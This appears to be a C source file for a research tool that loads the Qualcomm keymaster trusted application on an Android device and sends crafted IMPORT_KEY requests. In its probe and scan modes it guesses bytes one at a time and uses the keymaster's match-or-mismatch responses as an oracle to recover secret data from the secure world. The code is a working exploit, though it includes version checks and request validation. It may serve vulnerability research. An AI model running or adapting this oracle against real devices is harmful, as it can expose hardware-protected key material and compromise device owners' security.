#define _GNU_SOURCE
#include <dlfcn.h>
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/system_properties.h>
#include <unistd.h>

#include "km_oracle_cli.h"

#ifndef BLKGETSIZE64
#define BLKGETSIZE64 _IOR(0x12, 114, uint64_t)
#endif

#define SB_LEN 0x1000u
#define REQ_OFF 0x000u
#define RSP_OFF 0x600u
#define RSP_LEN (SB_LEN - RSP_OFF)

struct QSEECom_handle { unsigned char *ion_sbuffer; };
struct qseecom_ion_fd_info {
    struct {
        int32_t fd;
        uint32_t cmd_buf_offset;
    } data[4];
};
typedef int (*start_app_v2_fn)(struct QSEECom_handle **h, const char *appname,
                               void *trustlet, uint32_t len, uint32_t sb_len);
typedef int (*send_cmd_fn)(struct QSEECom_handle *h, void *sb, uint32_t sl,
                           void *rb, uint32_t rl);
typedef int (*send_modified_cmd_fn)(struct QSEECom_handle *h, void *sb, uint32_t sl,
                                    void *rb, uint32_t rl,
                                    const struct qseecom_ion_fd_info *info);
typedef int (*ion_open_fn)(void);
typedef int (*ion_close_fn)(int fd);
typedef int (*ion_alloc_fd_fn)(int fd, size_t len, size_t align,
                               unsigned int heap_mask, unsigned int flags,
                               int *handle_fd);

static send_cmd_fn g_send;
static send_modified_cmd_fn g_send_modified;

static uint32_t rd32(const uint8_t *p)
{
    return (uint32_t)p[0] | (uint32_t)p[1] << 8 |
           (uint32_t)p[2] << 16 | (uint32_t)p[3] << 24;
}

static int send_allowed(struct QSEECom_handle *h, uint8_t *req, uint32_t req_len,
                        uint8_t *rsp, uint32_t rsp_len,
                        const struct qseecom_ion_fd_info *modfd)
{
    uint32_t cmd;
    if (req_len < 4) abort();
    cmd = rd32(req);
    if (!km_oracle_cmd_allowed(cmd) ||
        (cmd == KM_CMD_GET_VERSION && !km_oracle_validate_get_version(req, req_len)) ||
        (cmd == KM_CMD_IMPORT_KEY && !km_oracle_validate_import_req(req, req_len))) {
        fprintf(stderr, "[guard] rejected command or non-oracle request\n");
        abort();
    }
    errno = 0;
    if (modfd)
        return g_send_modified(h, req, req_len, rsp, rsp_len, modfd);
    return g_send(h, req, req_len, rsp, rsp_len);
}

static int slurp(const char *path, unsigned char **out, size_t *outlen)
{
    struct stat st;
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    uint64_t size = 0;
    if (fstat(fd, &st) == 0 && st.st_size > 0) size = (uint64_t)st.st_size;
    if (size == 0 && ioctl(fd, BLKGETSIZE64, &size) < 0) size = 0;
    if (size == 0 || size > (16u << 20)) {
        close(fd);
        return -1;
    }
    unsigned char *b = malloc((size_t)size);
    if (!b) {
        close(fd);
        return -1;
    }
    size_t got = 0;
    while (got < size) {
        ssize_t n = read(fd, b + got, (size_t)size - got);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) break;
        got += (size_t)n;
    }
    close(fd);
    if (got != size) {
        free(b);
        return -1;
    }
    *out = b;
    *outlen = (size_t)size;
    printf("[ta] read-only partition bytes=%zu\n", *outlen);
    return 0;
}

static void usage(const char *name)
{
    fprintf(stderr,
            "usage (one operation per invocation):\n"
            "  %s --send get-version\n"
            "  %s --send control\n"
            "  %s --send modfd-control\n"
            "  %s --send mismatch\n"
            "  %s --send probe <target 0xb5..0xef> <known-hex|-> <guess-byte>\n"
            "  %s --send modfd-probe <target 0xb5..0xef> <known-hex|-> <guess-byte>\n",
            name, name, name, name, name, name);
}

int main(int argc, char **argv)
{
    struct km_oracle_spec spec;
    static uint8_t req[KM_REQ_MAX];
    size_t req_len = 0;
    int get_only = 0;
    int use_modfd = 0;
    int scan_mode = 0;

    memset(&spec, 0, sizeof spec);
    if (argc == 3 && !strcmp(argv[1], "--send") && !strcmp(argv[2], "get-version")) {
        get_only = 1;
    } else if (argc == 5 && !strcmp(argv[1], "--send") && !strcmp(argv[2], "scan") &&
               km_oracle_parse_probe(&spec, argv[3], argv[4], "00")) {
        scan_mode = 1;
    } else if (argc == 3 && !strcmp(argv[1], "--send") &&
               (!strcmp(argv[2], "control") || !strcmp(argv[2], "modfd-control") ||
                !strcmp(argv[2], "mismatch"))) {
        use_modfd = !strcmp(argv[2], "modfd-control");
        spec.mode = !strcmp(argv[2], "mismatch") ? KM_ORACLE_MISMATCH : KM_ORACLE_CONTROL;
    } else if (argc == 6 && !strcmp(argv[1], "--send") &&
               (!strcmp(argv[2], "probe") || !strcmp(argv[2], "modfd-probe")) &&
               km_oracle_parse_probe(&spec, argv[3], argv[4], argv[5])) {
        use_modfd = !strcmp(argv[2], "modfd-probe");
    } else {
        usage(argv[0]);
        return 2;
    }

    if (!get_only) {
        req_len = km_oracle_build_import_req(req, sizeof req, &spec);
        if (!req_len || req_len > RSP_OFF || !km_oracle_validate_import_req(req, req_len)) {
            fprintf(stderr, "[req] build or safety validation failed\n");
            return 1;
        }
        printf("[req] mode=%d e_len=%zu expected_total=%zu reqlen=%zu\n",
               spec.mode, km_oracle_e_len(&spec),
               km_oracle_expected_total(km_oracle_e_len(&spec)), req_len);
        if (spec.mode == KM_ORACLE_PROBE)
            printf("[req] target=0x%x known=%zu guess=0x%02x\n",
                   spec.target, spec.known_len, spec.guess);
    }

    void *lib = dlopen("/vendor/lib64/libQSEEComAPI.so", RTLD_NOW);
    if (!lib) {
        fprintf(stderr, "[lib] dlopen: %s\n", dlerror());
        return 1;
    }
    start_app_v2_fn start_v2 = (start_app_v2_fn)dlsym(lib, "QSEECom_start_app_V2");
    g_send = (send_cmd_fn)dlsym(lib, "QSEECom_send_cmd");
    if (use_modfd)
        g_send_modified = (send_modified_cmd_fn)dlsym(lib, "QSEECom_send_modified_cmd_64");
    if (!start_v2 || !g_send || (use_modfd && !g_send_modified)) {
        fprintf(stderr, "[lib] dlsym failed\n");
        return 1;
    }

    unsigned char *ta = NULL;
    size_t ta_len = 0;
    const char *ta_path = "/dev/block/bootdevice/by-name/keymaster";
    char slotted[128];
    if (slurp(ta_path, &ta, &ta_len)) {
        char slot[PROP_VALUE_MAX] = {0};
        __system_property_get("ro.boot.slot_suffix", slot);
        snprintf(slotted, sizeof slotted, "%s%s", ta_path, slot);
        ta_path = slotted;
        if (!slot[0] || slurp(ta_path, &ta, &ta_len)) {
            fprintf(stderr, "[ta] cannot read keymaster partition\n");
            return 1;
        }
    }

    struct QSEECom_handle *h = NULL;
    int lr = start_v2(&h, "keymaster64", ta, (uint32_t)ta_len, SB_LEN);
    printf("[load] QSEECom_start_app_V2 = %d (no unload will be requested)\n", lr);
    free(ta);
    if ((lr != 0 && lr != -4) || !h || !h->ion_sbuffer) {
        fprintf(stderr, "[load] failed\n");
        return 1;
    }
    uint8_t *sb = h->ion_sbuffer;

    memset(sb, 0, SB_LEN);
    sb[0] = 0x00;
    sb[1] = 0x02;
    sb[2] = sb[3] = 0;
    int r = send_allowed(h, sb + REQ_OFF, 4, sb + RSP_OFF, 0x14, NULL);
    int saved_errno = errno;
    printf("[km] GET_VERSION rc=%d errno=%d status=%d km=%u.%u ta=%u.%u\n",
           r, saved_errno, (int32_t)rd32(sb + RSP_OFF), rd32(sb + RSP_OFF + 4),
           rd32(sb + RSP_OFF + 8), rd32(sb + RSP_OFF + 12),
           rd32(sb + RSP_OFF + 16));
    if (r != 0 || rd32(sb + RSP_OFF) != 0) {
        fprintf(stderr, "[km] GET_VERSION failed, not sending IMPORT_KEY\n");
        return 1;
    }
    int analyzed_version = rd32(sb + RSP_OFF + 4) == 4 &&
                           rd32(sb + RSP_OFF + 8) == 0 &&
                           rd32(sb + RSP_OFF + 12) == 4 &&
                           rd32(sb + RSP_OFF + 16) == 0x215;
    if (get_only) return analyzed_version ? 0 : 4;
    if (!analyzed_version) {
        fprintf(stderr, "[km] version differs from analyzed TA, not sending IMPORT_KEY\n");
        return 4;
    }

    if (scan_mode) {
        for (unsigned g = 0; g < 256; g++) {
            spec.guess = (uint8_t)g;
            req_len = km_oracle_build_import_req(req, sizeof req, &spec);
            if (!req_len || req_len > RSP_OFF ||
                !km_oracle_validate_import_req(req, req_len)) {
                fprintf(stderr, "[scan] build or safety validation failed\n");
                return 1;
            }
            memset(sb, 0, SB_LEN);
            memcpy(sb + REQ_OFF, req, req_len);
            r = send_allowed(h, sb + REQ_OFF, (uint32_t)req_len, sb + RSP_OFF,
                             RSP_LEN, NULL);
            if (r != 0) {
                fprintf(stderr, "[scan] transport error at guess 0x%02x\n", g);
                return 4;
            }
            enum km_oracle_response res =
                km_oracle_classify_response(sb + RSP_OFF, RSP_LEN,
                                            km_oracle_e_len(&spec));
            if (res == KM_ORACLE_RESPONSE_MATCH) {
                printf("[scan] FOUND target=0x%x value=0x%02x\n", spec.target, g);
                return 0;
            }
            if (res == KM_ORACLE_RESPONSE_INCONCLUSIVE) {
                fprintf(stderr, "[scan] inconclusive at guess 0x%02x\n", g);
                return 4;
            }
        }
        fprintf(stderr, "[scan] NONE for target 0x%x\n", spec.target);
        return 3;
    }

    struct qseecom_ion_fd_info modfd;
    uint8_t *modfd_buf = MAP_FAILED;
    memset(&modfd, 0, sizeof modfd);
    if (use_modfd) {
        void *ion_lib = dlopen("/system/lib64/libion.so", RTLD_NOW);
        if (!ion_lib) {
            fprintf(stderr, "[ion] dlopen: %s\n", dlerror());
            return 1;
        }
        ion_open_fn ion_open = (ion_open_fn)dlsym(ion_lib, "ion_open");
        ion_alloc_fd_fn ion_alloc_fd = (ion_alloc_fd_fn)dlsym(ion_lib, "ion_alloc_fd");
        if (!ion_open || !ion_alloc_fd) {
            fprintf(stderr, "[ion] dlsym failed\n");
            return 1;
        }
        int ion = ion_open();
        int buffer_fd = -1;
        if (ion < 0 || ion_alloc_fd(ion, SB_LEN, SB_LEN, 1u << 19, 0, &buffer_fd) != 0 ||
            buffer_fd < 0) {
            fprintf(stderr, "[ion] qsecom_ta allocation failed: %s\n", strerror(errno));
            return 1;
        }
        modfd_buf = mmap(NULL, SB_LEN, PROT_READ | PROT_WRITE, MAP_SHARED, buffer_fd, 0);
        if (modfd_buf == MAP_FAILED) {
            fprintf(stderr, "[ion] mmap failed: %s\n", strerror(errno));
            return 1;
        }
        memset(modfd_buf, 0xa5, SB_LEN);
        uint32_t patch_off = KM_REQ_LEN - 8;
        if (patch_off < KM_KEYDATA_OFF + rd32(req + 20) || patch_off + 8 > req_len) {
            fprintf(stderr, "[modfd] patch offset is not unused request padding\n");
            return 1;
        }
        modfd.data[0].fd = buffer_fd;
        modfd.data[0].cmd_buf_offset = patch_off;
        printf("[modfd] qsecom_ta buffer=4KB patch_offset=%#x outside keydata\n", patch_off);
    }

    memset(sb, 0, SB_LEN);
    memcpy(sb + REQ_OFF, req, req_len);
    printf("[km] sending one bounded IMPORT_KEY probe\n");
    fflush(stdout);
    r = send_allowed(h, sb + REQ_OFF, (uint32_t)req_len, sb + RSP_OFF, RSP_LEN,
                     use_modfd ? &modfd : NULL);
    saved_errno = errno;
    int32_t status = (int32_t)rd32(sb + RSP_OFF);
    printf("[km] IMPORT_KEY rc=%d errno=%d (%s) status=%d (0x%x)\n",
           r, saved_errno, strerror(saved_errno), status, (uint32_t)status);
    printf("[km] rsp total=%u blob_off=%u blob_len=%u\n",
           rd32(sb + RSP_OFF + 4), rd32(sb + RSP_OFF + 8), rd32(sb + RSP_OFF + 12));
    if (r != 0) {
        fprintf(stderr, "[result] INCONCLUSIVE: transport or TA error\n");
        return 4;
    }
    if (use_modfd) {
        for (size_t i = 0; i < SB_LEN; i++) {
            if (modfd_buf[i] != 0xa5) {
                fprintf(stderr, "[modfd] INCONCLUSIVE: buffer changed at %#zx\n", i);
                return 4;
            }
        }
        printf("[modfd] sentinel unchanged after ordinary control import\n");
    }

    enum km_oracle_response result =
        km_oracle_classify_response(sb + RSP_OFF, RSP_LEN, km_oracle_e_len(&spec));
    if (result == KM_ORACLE_RESPONSE_MATCH) {
        printf("[result] MATCH: compare continued and the exact expected import response returned\n");
        return spec.mode == KM_ORACLE_MISMATCH ? 1 : 0;
    }
    if (result == KM_ORACLE_RESPONSE_MISMATCH) {
        printf("[result] MISMATCH: status -44 with a zeroed error response\n");
        if (spec.mode == KM_ORACLE_MISMATCH) return 0;
        return spec.mode == KM_ORACLE_PROBE ? 3 : 1;
    }
    fprintf(stderr, "[result] INCONCLUSIVE: not a validated match or mismatch response\n");
    return 4;
}
